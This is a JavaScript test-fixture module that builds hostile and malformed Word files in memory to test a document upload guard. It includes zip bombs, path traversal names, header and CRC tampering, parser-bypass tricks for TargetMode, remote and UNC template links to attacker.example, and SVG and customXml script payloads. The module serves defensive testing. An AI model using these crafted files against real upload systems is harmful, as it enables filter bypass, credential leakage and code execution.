// Word files for the upload guard's tests, built in memory so no harmful sample is ever
// committed or written to disk. Each builder returns a Uint8Array.
//
//   cleanDocx()            a small, valid .docx the guard must accept
//   docmContentType()      the main part declared as macro-enabled (.docm)
//   vbaProject()           word/vbaProject.bin (a macro project)
//   oleEmbedding()         word/embeddings/oleObject1.bin
//   activeX()              word/activeX/activeX1.xml
//   externalImage()        a picture linked from the web (TargetMode="External"), no hyperlink
//   remoteTemplate()       attachedTemplate pointing to http://
//   altChunk()             a w:altChunk in the body
//   customXmlScript()      a customXml item carrying a script
//   oversized()            an 11 MB file
//   tooManyEntries()       501 entries
//   zipBomb()              a ~1 KB entry that expands to 200 KB (ratio about 200)
//   pathTraversal()        an entry named ../evil.xml
//   pngRenamed()           a PNG picture with a .docx name
//
// Review round 1 (bypasses of the first guard):
//   charRefTargetMode()    TargetMode="Ext&#101;rnal"
//   gtInAttributeValue()   a '>' inside Target before TargetMode="External"
//   spacedTargetMode()     TargetMode=" External "
//   utf16Rels()            a .rels part in UTF-16LE with a BOM
//   declaredEncoding()     a part that declares encoding="ISO-8859-1"
//   doctypeRels()          a .rels part with <!DOCTYPE> and <!ENTITY> (entity expansion)
//   undefinedEntity()      an attribute using &ext; (no DTD defines it)
//   duplicateAttribute()   TargetMode given twice, Internal then External
//   xmlPartByContentType() word/body.dat, declared XML by an Override, holding w:altChunk
//   wrongOfficeDocument()  _rels/.rels points the main document somewhere else
//   sizeLie()              an entry whose header says 100 KB but which inflates to 4 MB
//   crcMismatch()          an entry whose CRC does not match its data
//   duplicateName()        two entries with the same name
//   caseVariantNames()     word/document.xml and Word/Document.xml
//   backslashName()        word\evil.xml
//   absoluteName()         /word/evil.xml
//   overTotal()            55 entries of 1 MB each (55 MB in all, ratio under 100 each)
//   unknownCompression()   an entry with compression method 12 (bzip2)
//   upperVbaProject()      Word/VBAPROJECT.BIN
//   vbaContentType()       an Override declaring application/vnd.ms-office.vbaProject
//   fileHostTemplate()     attachedTemplate at file://attacker.example/share/t.dotm
//   uncTemplate()          attachedTemplate at \\attacker.example\share\t.dotm
//
// Review round 2:
//   hiddenRecord()         a trailing word/vbaProject.bin record hidden by lowering the entry count
//   trailingData()         bytes after the end-of-central-directory record
//   svgPicture(svg)        a picture part word/media/image1.svg (image/svg+xml) holding `svg`
//   SVG_WITH_DOCTYPE, SVG_WITH_SCRIPT, SVG_WITH_FOREIGN_OBJECT, SVG_WITH_ONLOAD   sample pictures
const { zipSync, strToU8 } = require("fflate");

const MAIN = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";
const W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";
const R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

function contentTypes(mainType = MAIN, extra = "") {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
    '<Default Extension="xml" ContentType="application/xml"/>' +
    `<Override PartName="/word/document.xml" ContentType="${mainType}"/>` +
    extra +
    "</Types>"
  );
}

function rels(list) {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
    list.join("") +
    "</Relationships>"
  );
}

const ROOT_RELS = rels([
  `<Relationship Id="rId1" Type="${R}/officeDocument" Target="word/document.xml"/>`,
]);

function documentXml(body = '<w:p><w:r><w:t>{{student.name}}</w:t></w:r></w:p>') {
  return (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    `<w:document xmlns:w="${W}" xmlns:r="${R}"><w:body>${body}</w:body></w:document>`
  );
}

/** The parts of a clean document, as name -> string or Uint8Array (or [data, options]). */
function baseParts() {
  return {
    "[Content_Types].xml": contentTypes(),
    "_rels/.rels": ROOT_RELS,
    "word/document.xml": documentXml(),
    "word/_rels/document.xml.rels": rels([]),
  };
}

function build(parts) {
  const files = {};
  for (const [name, value] of Object.entries(parts)) {
    if (Array.isArray(value)) files[name] = [typeof value[0] === "string" ? strToU8(value[0]) : value[0], value[1]];
    else files[name] = typeof value === "string" ? strToU8(value) : value;
  }
  return zipSync(files);
}

const with_ = (changes) => build({ ...baseParts(), ...changes });

/** Deterministic bytes that do not compress. */
function noise(length, seed = 1) {
  const out = new Uint8Array(length);
  let x = seed >>> 0 || 1;
  for (let i = 0; i < length; i++) {
    x ^= x << 13;
    x ^= x >>> 17;
    x ^= x << 5;
    out[i] = x & 0xff;
  }
  return out;
}

/**
 * Changes one entry in a built zip, in both its central directory record and its
 * local header: { name } (same length), { method }, { originalSize } or { crc }.
 */
function patchEntry(zip, entryName, changes) {
  const bytes = new Uint8Array(zip);
  const view = new DataView(bytes.buffer);
  let eocd = bytes.length - 22;
  while (view.getUint32(eocd, true) !== 0x06054b50) eocd--;
  const count = view.getUint16(eocd + 10, true);
  let at = view.getUint32(eocd + 16, true);
  for (let i = 0; i < count; i++) {
    const nameLength = view.getUint16(at + 28, true);
    const total = 46 + nameLength + view.getUint16(at + 30, true) + view.getUint16(at + 32, true);
    const name = Buffer.from(bytes.subarray(at + 46, at + 46 + nameLength)).toString("utf8");
    if (name === entryName) {
      const local = view.getUint32(at + 42, true);
      if (changes.name !== undefined) {
        const next = strToU8(changes.name);
        if (next.length !== nameLength) throw new Error("patchEntry: the new name must have the same length");
        bytes.set(next, at + 46);
        bytes.set(next, local + 30);
      }
      if (changes.method !== undefined) {
        view.setUint16(at + 10, changes.method, true);
        view.setUint16(local + 8, changes.method, true);
      }
      if (changes.originalSize !== undefined) {
        view.setUint32(at + 24, changes.originalSize, true);
        view.setUint32(local + 22, changes.originalSize, true);
      }
      if (changes.crc !== undefined) {
        view.setUint32(at + 16, changes.crc, true);
        view.setUint32(local + 14, changes.crc, true);
      }
      return bytes;
    }
    at += total;
  }
  throw new Error(`patchEntry: no entry ${entryName}`);
}

const externalImageRels = (targetMode) =>
  rels([`<Relationship Id="rId5" Type="${R}/image" Target="http://attacker.example/pixel.png" TargetMode="${targetMode}"/>`]);

const templateRels = (target) => ({
  "word/settings.xml": `<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="${W}" xmlns:r="${R}"><w:attachedTemplate r:id="rId1"/></w:settings>`,
  "word/_rels/settings.xml.rels": rels([
    `<Relationship Id="rId1" Type="${R}/attachedTemplate" Target="${target}" TargetMode="External"/>`,
  ]),
});

module.exports = {
  patchEntry,

  cleanDocx: () => build(baseParts()),

  charRefTargetMode: () => with_({ "word/_rels/document.xml.rels": externalImageRels("Ext&#101;rnal") }),

  gtInAttributeValue: () =>
    with_({
      "word/_rels/document.xml.rels": rels([
        `<Relationship Id="rId5" Type="${R}/image" Target="http://attacker.example/p.png?x=>" TargetMode="External"/>`,
      ]),
    }),

  spacedTargetMode: () => with_({ "word/_rels/document.xml.rels": externalImageRels(" External ") }),

  utf16Rels: () => {
    const xml = "﻿" + externalImageRels("External").replace('encoding="UTF-8"', 'encoding="UTF-16"');
    return with_({ "word/_rels/document.xml.rels": new Uint8Array(Buffer.from(xml, "utf16le")) });
  },

  declaredEncoding: () =>
    with_({ "word/_rels/document.xml.rels": externalImageRels("Internal").replace('encoding="UTF-8"', 'encoding="ISO-8859-1"') }),

  doctypeRels: () =>
    with_({
      "word/_rels/document.xml.rels":
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]>' +
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>',
    }),

  undefinedEntity: () => with_({ "word/_rels/document.xml.rels": externalImageRels("&ext;") }),

  duplicateAttribute: () =>
    with_({
      "word/_rels/document.xml.rels": rels([
        `<Relationship Id="rId5" Type="${R}/image" Target="http://attacker.example/p.png" TargetMode="Internal" TargetMode="External"/>`,
      ]),
    }),

  xmlPartByContentType: () =>
    with_({
      "[Content_Types].xml": contentTypes(
        MAIN,
        '<Override PartName="/word/body.dat" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/>'
      ),
      "word/body.dat": `<?xml version="1.0" encoding="UTF-8"?><w:hdr xmlns:w="${W}" xmlns:r="${R}"><w:altChunk r:id="rId9"/></w:hdr>`,
    }),

  wrongOfficeDocument: () =>
    with_({
      "_rels/.rels": rels([`<Relationship Id="rId1" Type="${R}/officeDocument" Target="word/other.xml"/>`]),
      "word/other.xml": documentXml(),
    }),

  sizeLie: () => {
    const data = new Uint8Array(4 * 1024 * 1024);
    data.set(noise(2000, 6));
    return patchEntry(with_({ "word/styles.xml": data }), "word/styles.xml", { originalSize: 100 * 1024 });
  },

  crcMismatch: () => patchEntry(build(baseParts()), "word/document.xml", { crc: 0x12345678 }),

  duplicateName: () =>
    patchEntry(with_({ "word/documenX.xml": "<x/>" }), "word/documenX.xml", { name: "word/document.xml" }),

  caseVariantNames: () => with_({ "Word/Document.xml": documentXml() }),

  backslashName: () => with_({ "word\\evil.xml": "<evil/>" }),

  absoluteName: () => with_({ "/word/evil.xml": "<evil/>" }),

  overTotal: () => {
    const parts = baseParts();
    for (let i = 0; i < 55; i++) {
      // ~11 KB that does not compress, then zeros: 1 MB expanded, ratio about 90.
      const data = new Uint8Array(1024 * 1024);
      data.set(noise(11 * 1024, 100 + i));
      parts[`word/media/filler${i}.txt`] = data;
    }
    return build(parts);
  },

  unknownCompression: () => patchEntry(build(baseParts()), "word/document.xml", { method: 12 }),

  upperVbaProject: () => with_({ "Word/VBAPROJECT.BIN": noise(256, 7) }),

  vbaContentType: () =>
    with_({
      "[Content_Types].xml": contentTypes(
        MAIN,
        '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
      ),
    }),

  fileHostTemplate: () => with_(templateRels("file://attacker.example/share/t.dotm")),

  uncTemplate: () => with_(templateRels("\\\\attacker.example\\share\\t.dotm")),

  hiddenRecord: () => {
    // zipSync writes entries in key order, so word/vbaProject.bin is the last directory record.
    const zip = with_({ "word/vbaProject.bin": new Uint8Array([1, 2, 3]) });
    const view = new DataView(zip.buffer, zip.byteOffset, zip.byteLength);
    const eocd = zip.length - 22;
    view.setUint16(eocd + 8, view.getUint16(eocd + 8, true) - 1, true);
    view.setUint16(eocd + 10, view.getUint16(eocd + 10, true) - 1, true);
    return zip;
  },

  trailingData: () => {
    const zip = build(baseParts());
    const out = new Uint8Array(zip.length + 16);
    out.set(zip);
    return out;
  },

  svgPicture: (svg) =>
    with_({
      "[Content_Types].xml": contentTypes(MAIN, '<Default Extension="svg" ContentType="image/svg+xml"/>'),
      "word/media/image1.svg": svg,
    }),

  SVG_WITH_DOCTYPE:
    '<?xml version="1.0" encoding="utf-8"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY ns_svg "http://www.w3.org/2000/svg">]>' +
    '<svg xmlns="&ns_svg;" width="10" height="10"><rect width="10" height="10" fill="#003366"/></svg>',
  SVG_WITH_SCRIPT: '<svg xmlns="http://www.w3.org/2000/svg"><SCRIPT>alert(1)</SCRIPT></svg>',
  SVG_WITH_FOREIGN_OBJECT:
    '<svg xmlns="http://www.w3.org/2000/svg"><foreignobject><body xmlns="http://www.w3.org/1999/xhtml">x</body></foreignobject></svg>',
  SVG_WITH_ONLOAD: '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',

  docmContentType: () =>
    with_({ "[Content_Types].xml": contentTypes("application/vnd.ms-word.document.macroEnabled.main+xml") }),

  vbaProject: () => with_({ "word/vbaProject.bin": noise(256, 2) }),

  oleEmbedding: () => with_({ "word/embeddings/oleObject1.bin": noise(256, 3) }),

  activeX: () =>
    with_({
      "word/activeX/activeX1.xml":
        '<?xml version="1.0" encoding="UTF-8"?><ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" ax:classid="{8BD21D40-EC42-11CE-9E0D-00AA006002F3}"/>',
    }),

  externalImage: () =>
    with_({
      "word/_rels/document.xml.rels": rels([
        `<Relationship Id="rId5" Type="${R}/image" Target="http://attacker.example/pixel.png" TargetMode="External"/>`,
      ]),
    }),

  remoteTemplate: () =>
    with_({
      "word/settings.xml": `<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="${W}" xmlns:r="${R}"><w:attachedTemplate r:id="rId1"/></w:settings>`,
      "word/_rels/settings.xml.rels": rels([
        `<Relationship Id="rId1" Type="${R}/attachedTemplate" Target="http://attacker.example/template.dotm" TargetMode="External"/>`,
      ]),
    }),

  altChunk: () =>
    with_({
      "word/document.xml": documentXml('<w:altChunk r:id="rId9"/><w:p/>'),
      "word/afchunk.mht": "MIME-Version: 1.0\r\n\r\n<html><body>hidden</body></html>",
    }),

  customXmlScript: () =>
    with_({
      "customXml/item1.xml": '<?xml version="1.0"?><root><script>alert(1)</script></root>',
    }),

  oversized: () => with_({ "word/media/filler.bin.txt": [noise(11 * 1024 * 1024, 4), { level: 0 }] }),

  tooManyEntries: () => {
    const parts = baseParts();
    const need = 501 - Object.keys(parts).length;
    for (let i = 0; i < need; i++) parts[`word/glossary/part${i}.xml`] = "<x/>";
    return build(parts);
  },

  zipBomb: () => {
    // About 670 bytes that do not compress, then zeros: ~1 KB compressed, 200 KB expanded.
    const data = new Uint8Array(200 * 1024);
    data.set(noise(670, 5));
    return with_({ "word/styles.xml": data });
  },

  pathTraversal: () => with_({ "../evil.xml": "<evil/>" }),

  pngRenamed: () => {
    const png = new Uint8Array(64);
    png.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    return png;
  },
};
